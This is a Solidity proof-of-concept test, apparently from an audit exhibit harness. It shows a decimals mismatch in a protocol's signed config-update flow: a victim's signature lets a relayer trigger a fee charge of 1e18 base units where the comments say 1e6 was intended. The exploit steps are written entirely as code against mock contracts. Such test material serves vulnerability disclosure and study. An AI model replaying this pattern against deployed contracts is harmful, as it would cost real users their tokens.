// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9113_L10b1_r3 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant RELAYER_PK = 0xB0B;
    string constant BASE64_PROPOSAL = "proposal";
    string constant SERVER_URL = "app.crestal.network";
    string constant UPDATED_CONFIG = "updatedConfig";

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address relayer = vm.addr(RELAYER_PK);

        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        // Limiting conditions: owner configures the fee, victim signs the update.
        _impact("cond_admin_action", 1);
        _impact("cond_victim_signature", 1);

        // Normal owner configuration: register payment token and set the documented
        // 1-token update fee (expressed in 18-decimal whole-token units).
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1e18);

        // Normal user setup: victim holds tokens and approves the protocol for fees.
        mockToken.mint(victim, 10e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 10e18);

        // Victim creates a deployment request (cost 0) so requestID exists, owned by victim.
        bytes32 pid = keccak256("project1");
        vm.prank(victim);
        bytes32 reqID = blueprint.createAgentWithToken(pid, BASE64_PROPOSAL, workerAddress, SERVER_URL, address(mockToken));

        // Victim signs the update config digest (normal use of the WithSig flow).
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, UPDATED_CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);

        // Relayer submits the signed update; contract charges 1e18 base units from victim.
        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqID, UPDATED_CONFIG, sig);

        uint256 balAfter = mockToken.balanceOf(victim);
        uint256 loss = balBefore - balAfter;

        // Overcharge: victim paid 1e18 base units instead of the intended 1e6 (1 USDC at 6 decimals).
        _impact("victim_loss_base_units", loss);
        assertEq(loss, 1e18, "victim should be overcharged 1e18 base units");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 1e18, "fee wallet should receive 1e18");
    }
}
